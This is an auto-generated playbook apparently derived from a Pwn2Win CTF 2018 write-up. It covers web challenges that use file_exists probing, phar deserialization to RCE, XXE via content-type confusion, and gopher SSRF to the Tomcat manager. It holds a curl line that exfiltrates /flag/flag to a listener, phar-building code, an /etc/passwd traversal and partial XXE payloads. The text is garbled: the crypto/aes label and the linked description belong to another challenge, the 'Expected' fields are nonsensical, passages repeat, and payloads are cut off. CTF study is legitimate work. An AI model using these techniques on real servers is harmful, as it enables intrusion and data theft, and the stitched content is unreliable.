# Pwn2Win CTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7D9D7061E2AD163A`
> Repository: balsn/ctf_writeup
> Original path: 20181130-pwn2winctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181130-pwn2winctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** 20181130 Pwn 2 Winctf
**Difficulty:** 

## Description

sasdf https://sasdf.cf/ctf/writeup/2018/pwn2win/rev/back_to_bletchley_park/

## Concept

sasdf https://sasdf.cf/ctf/writeup/2018/pwn2win/rev/back_to_bletchley_park/

## Objective

Reproduce the documented solution for Pwn2Win CTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Berg’s Club
- Identify The Function
- RCE
- Information Leak

## Tools

curl, netcat, python, pwntools, file, docker

## Phases

### analysis: Berg’s Club

bookgin In this challenge, we can upload a JPEG image to the server. We can also check the log page but it will return monolog is not prepared. Additionally, we can share this image to others. The share feature will check if the image exists or not. For instance:

Documented artifact:
# no error
http://{target_ip}/share/uploads%2Fb7a41ed641bf590cec346e0bdede04a8.jpg

# return error
http://{target_ip}/share/uploads%2Faaaaa

# no error
http://{target_ip}/share/%2fetc%2fpasswd

**Expected:** return monolog is not prepared.

### analysis: Identify The Function

But one thing is interesting: it does not return an error if it's a directory: Since we know the backend is PHP, we can try to profile the function. I guess is file_exists because of this bahavior below. The results from server side are exactly the same as file_exists.

Documented artifact:
php > var_dump(file_exists('/home/ubuntu/../ubuntu/../ubuntu'));
bool(true)
php > var_dump(file_exists('/home/ubuntu/../aaaaubuntu/../ubuntu'));
bool(false)

**Expected:** # no error
http://{target_ip}/share/uploads

### exploitation: RCE

Ok, so we can upload an image, and the server side will use file_exist to check. How can we RCE? Although we cannot simply upload a webshell, we are able to upload an image with almost arbitrary content. If we can deserialize this file, it's possible to get RCE. But how can we leverage file_exist to deserialize the image? Here is a good example: how an innocuous getimagesize() function turns into RCE. Also, one of Orange Tsai's challenge in HITCON 2017 is also about unsafe phar:// deserializatio

```bash
curl {target_ip}:12345 -F "a=`cat /flag/flag 2>&1`"
```

**Expected:** null]
            )
        );
        unlink('pwn.phar');
        $p = new \Phar('pwn.phar', 0); 
        $p['file.txt'] = 'test';
        $p->setMetadata($a);
        $p->setStub("\xff\xd8\xff\xe0\x0a");
        return $a; 
    }   
}

### analysis: Information Leak

Let's first try to add a message but it's not a valid JSON format. We get this juicy error information (some are omitted): The footer in the error page and the header of the server indicate the backend is Apache Tomcat/6.0.26 + Apache-Coyote/1.1. The server uses jersey library to parse JSON. However, the class is named JsonXmlStreamReader. We know that in XML, there is a notorious vulnerability called XXE_Processing). Maybe it's possible to include external entity in JSON? After some Google, I f

Documented artifact:
javax.servlet.ServletException: Servlet execution threw an exception
java.lang.Error: Error: could not match input com.sun.jersey.json.impl.reader.JsonLexer.zzScanError(JsonLexer.java:491)
com.sun.jersey.json.impl.reader.JsonLexer.yylex(JsonLexer.java:736) 
com.sun.jersey.json.impl.reader.JsonXmlStreamReader.nextToken(JsonXmlStreamReader.java:160) 
com.sun.jersey.json.impl.reader.JsonXmlStreamReader.readNext(JsonXmlStreamReader.java:187) 
com.sun.jersey.json.impl.reader.JsonXmlStreamReader.readNext(JsonXmlStreamReader.java:178) 
com.sun.jersey.json.impl.reader.JsonXmlStreamReader.next(JsonXmlStreamReader.java:448) 
com.sun.xml.bind.v2.runtime.unmarshaller.StAXStreamConnector.bridge(StAXStreamConnector.java:197) 
com.sun.xml.bind.v2.runtime.unmarshaller.UnmarshallerImpl.unmarshal0(UnmarshallerImpl.java:366) 
com.sun.xml.bind.v2.runtime.unmarshaller.UnmarshallerImpl.unmarshal(UnmarshallerImpl.java:345) 
com.sun.jersey.json.impl.BaseJSONUnmarshaller.unmarshalJAXBEle

### analysis: XML or JSON?

Then I build the jersey server from this example to test the parser myself. In the example above, the application/json header needs to be explicitly set. I start to wonder what if I set to other type? And bingo! It works! The server will parse the request body according to the content-type header. Therefore that's try XXE: Note that XXE can also be used to list directory! ] will list all the file and directory on the root. The flag is in /flag/flag. CTF-BR{TYPE_CONFUSION_ON_APIS_ARE_LOVELY_WITH_

```bash
curl -X PUT '{target_ip}:8080/rest/messages' -H 'Content-Type: application/xml; charset=utf-8' -d @mar2.xml -sD -
```

### analysis: XML or JSON? (command 2)

Then I build the jersey server from this example to test the parser myself. In the example above, the application/json header needs to be explicitly set. I start to wonder what if I set to other type? And bingo! It works! The server will parse the request body according to the content-type header. Therefore that's try XXE: Note that XXE can also be used to list directory! ] will list all the file and directory on the root. The flag is in /flag/flag. CTF-BR{TYPE_CONFUSION_ON_APIS_ARE_LOVELY_WITH_

Documented artifact:
                                                                

2
msg
xml

### analysis: XML or JSON? (command 3)

Then I build the jersey server from this example to test the parser myself. In the example above, the application/json header needs to be explicitly set. I start to wonder what if I set to other type? And bingo! It works! The server will parse the request body according to the content-type header. Therefore that's try XXE: Note that XXE can also be used to list directory! ] will list all the file and directory on the root. The flag is in /flag/flag. CTF-BR{TYPE_CONFUSION_ON_APIS_ARE_LOVELY_WITH_

Documented artifact:

]>                                                             

&xxe;
xml

### analysis: Tomcat Manager

The only ability currently we have is file inclusion. However, since XXE includes the file in XML, the whole xml has to be parsed to XML correctly. Otherwise it will return an error. For example, we cannot read html, xml or most binary file. They will break the whole XML structure. In /etc/passwd we found the home directory of Apache tomcat 6.0 is in /opt/tomcat. In the directory and we found: the manager directory. That means we might be able to access Apache Tomcat manager interface. However,

Documented artifact:

]>                                                             

&xxe;
xml

**Expected:** return an error.

### analysis: Tomcat Manager (command 2)

The only ability currently we have is file inclusion. However, since XXE includes the file in XML, the whole xml has to be parsed to XML correctly. Otherwise it will return an error. For example, we cannot read html, xml or most binary file. They will break the whole XML structure. In /etc/passwd we found the home directory of Apache tomcat 6.0 is in /opt/tomcat. In the directory and we found: the manager directory. That means we might be able to access Apache Tomcat manager interface. However,

Documented artifact:

%asd;
%c;
]>

&rrr;
xml

**Expected:** return an error.

### analysis: Tomcat Manager (command 3)

The only ability currently we have is file inclusion. However, since XXE includes the file in XML, the whole xml has to be parsed to XML correctly. Otherwise it will return an error. For example, we cannot read html, xml or most binary file. They will break the whole XML structure. In /etc/passwd we found the home directory of Apache tomcat 6.0 is in /opt/tomcat. In the directory and we found: the manager directory. That means we might be able to access Apache Tomcat manager interface. However,

Documented artifact:

">

**Expected:** return an error.

### analysis: Almighty Gopher

Since the HTTP protocol in this JAVA XML has no support of HTTP basic authentication, we have to leverage gopher to make the following request: 1. The host header is necessary. Otherwise Apache server will return an error. 2. Connection: close is essential. By default gopher protocol doesn't close the connection. This will make the whole connection hang. Therefore we should ask the server side to close the connection. Simply use URL encoding (percent-encoding) to insert CRLF. And our payload wor

Documented artifact:
GET /manager/list HTTP/1.1
Host: localhost:8080
Authorization: Basic YWRtaW46c3VwM3JzM2NyM3RwNHNzYzBkMw==
Connection: close

**Expected:** return an error.

### analysis: Almighty Gopher (command 2)

Since the HTTP protocol in this JAVA XML has no support of HTTP basic authentication, we have to leverage gopher to make the following request: 1. The host header is necessary. Otherwise Apache server will return an error. 2. Connection: close is essential. By default gopher protocol doesn't close the connection. This will make the whole connection hang. Therefore we should ask the server side to close the connection. Simply use URL encoding (percent-encoding) to insert CRLF. And our payload wor

Documented artifact:

]>

&rrr;
dd

**Expected:** return an error.

## Failed Approaches / Negative Results

- Upload a webshell via image uploading API
- The server will rename the file, and it will also check the content to make sure it's JPG.
- Exploit getimagesize()?
- If the server uses getimagesize() we can also inject phar://IMAGE_PATH to trigger the deserialization and RCE. Refer to this. However I didn't try that because I have more confidence the server is using file_exists in the share API.
- Bypass gopher replacement
- Percent-encoding doesn't work because gopher will replace it. Sending raw byte doesn't work either due to XML parsing failure.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20181130-pwn2winctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181130-pwn2winctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
